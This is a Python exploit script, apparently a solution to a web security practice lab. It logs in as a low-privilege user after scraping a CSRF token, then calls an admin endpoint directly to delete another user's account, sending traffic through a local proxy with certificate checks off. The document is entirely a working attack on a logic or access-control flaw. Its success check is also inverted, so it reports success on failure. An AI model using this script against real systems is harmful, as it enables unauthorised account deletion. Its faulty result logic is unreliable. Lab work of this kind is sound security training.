import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def get_csrf_token(s,url):
	r=s.get(url+'/login',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input")['value']
	return csrf

def business_logic_flaw(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',allow_redirects=False,data=data,verify=False,proxies=proxies)
	res=s.get(url+'/admin/delete?username=carlos',verify=False,proxies=proxies)
	if "Congratulations" not in res.text:
		print("[+] Successfully deleted user Carlos")
	else:
		print("[-] Not successful exploit")

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	business_logic_flaw(s,url)
